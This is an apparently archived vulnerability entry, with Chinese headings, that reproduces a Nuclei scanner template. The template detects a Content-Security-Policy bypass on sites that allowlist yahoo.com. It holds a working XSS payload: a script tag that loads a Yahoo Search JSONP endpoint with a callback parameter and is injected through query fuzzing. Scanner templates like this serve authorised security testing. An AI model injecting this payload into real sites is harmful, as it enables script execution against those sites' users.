---
title: 'yahoo-search-csp-bypass: Content-Security-Policy Bypass - Yahoo Search'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Yahoo Search
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yahoo-search-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/UXPe37Lgr4bInkD5WlSTVwwFxtPAGoIF2eHIO_mnLLJunhT70BSnyPbGEbl1IoL9ZRL_1nj_KPJO4FVePOwNNAVeJF1PgeW0UGXmPTn8aUm0mk3PSCo
references:
- https://s4e.io/tools/yahoo-search-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
---

# yahoo-search-csp-bypass: Content-Security-Policy Bypass - Yahoo Search

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UXPe37Lgr4bInkD5WlSTVwwFxtPAGoIF2eHIO_mnLLJunhT70BSnyPbGEbl1IoL9ZRL_1nj_KPJO4FVePOwNNAVeJF1PgeW0UGXmPTn8aUm0mk3PSCo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Yahoo Search
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yahoo-search-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yahoo Search
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yahoo-search,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yahoo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yahoo_search_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://search.yahoo.com/sugg/gossip/gossip-us-ura/?f=1&.crumb=wYtclSpdh3r&output=sd1&command=&pq=&l=1&bm=3&appid=exp-ats1.l7.search.vip.ir2.yahoo.com&t_stmp=1571806738592&nresults=10&bck=1he6d8leq7ddu%26b%3D3%26s%3Dcb&csrcpvid=8wNpljk4LjEYuM1FXaO1vgNfMTk1LgAAAAA5E2a9&vtestid=&mtestid=&spaceId=1197804867&callback=confirm"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yahoo_search_csp_xss == true"
# digest: 490a00463044022063eec4b98be8a13b5788179b416b8b460280cb32aa8c8f09a9599fa53740063a0220264f72676ed9a010d6cf09d30ba3cefc15f398a80afda758e6aa72b1a6ce3569:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yahoo-search-csp-bypass-content-security-policy-bypass-yahoo-search.yaml`](../../pocs/2025/2025_yahoo-search-csp-bypass-content-security-policy-bypass-yahoo-search.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yahoo-search-csp-bypass.yaml
- https://s4e.io/tools/yahoo-search-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass
